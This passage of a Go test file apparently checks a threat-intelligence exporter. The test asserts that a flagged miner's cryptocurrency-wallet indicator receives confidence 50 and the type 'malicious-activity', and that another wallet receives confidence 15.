		t.Fatalf("store: %+v %+v %q", m, o, why)
	}
	c.flag(s.T.Root(note).ID, "login") // hostile for another reason
	inds := bundleIndicators(t, c)
	if x := inds["[cryptocurrency-wallet:value = '"+xmr+"']"]; x == nil || x["confidence"] != 50.0 || !slices.Contains(x["indicator_types"].([]any), "malicious-activity") {
		t.Errorf("the miner's wallet: %v", x)
	}
	if x := inds["[cryptocurrency-wallet:value = '"+other+"']"]; x == nil || x["confidence"] != 15.0 {
		t.Errorf("the other wallet: %v", x)
	}
}
